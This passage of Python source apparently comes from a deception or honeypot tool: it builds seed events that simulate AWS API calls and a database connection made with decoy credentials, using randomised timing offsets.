                aws={"service": svc, "operation": op, "region": "sa-east-1"},
                status=st,
                latency_ms=70,
                credential_key=aws_key,
            )
        )
    if db_key:
        t += rng.uniform(4, 12)
        out.append(
            SeedEvent(
                offset_s=round(t, 2),
                protocol=Protocol.DB,
                action=EventAction.DB_CONNECT,
                src_ip=ip,
                decoy_key=db_key,
                db={"username": "pix_app_rw", "database": "pixcore", "application_name": "psql"},
                status=0,
                latency_ms=25,
                credential_key=db_key,
            )
        )
    return out
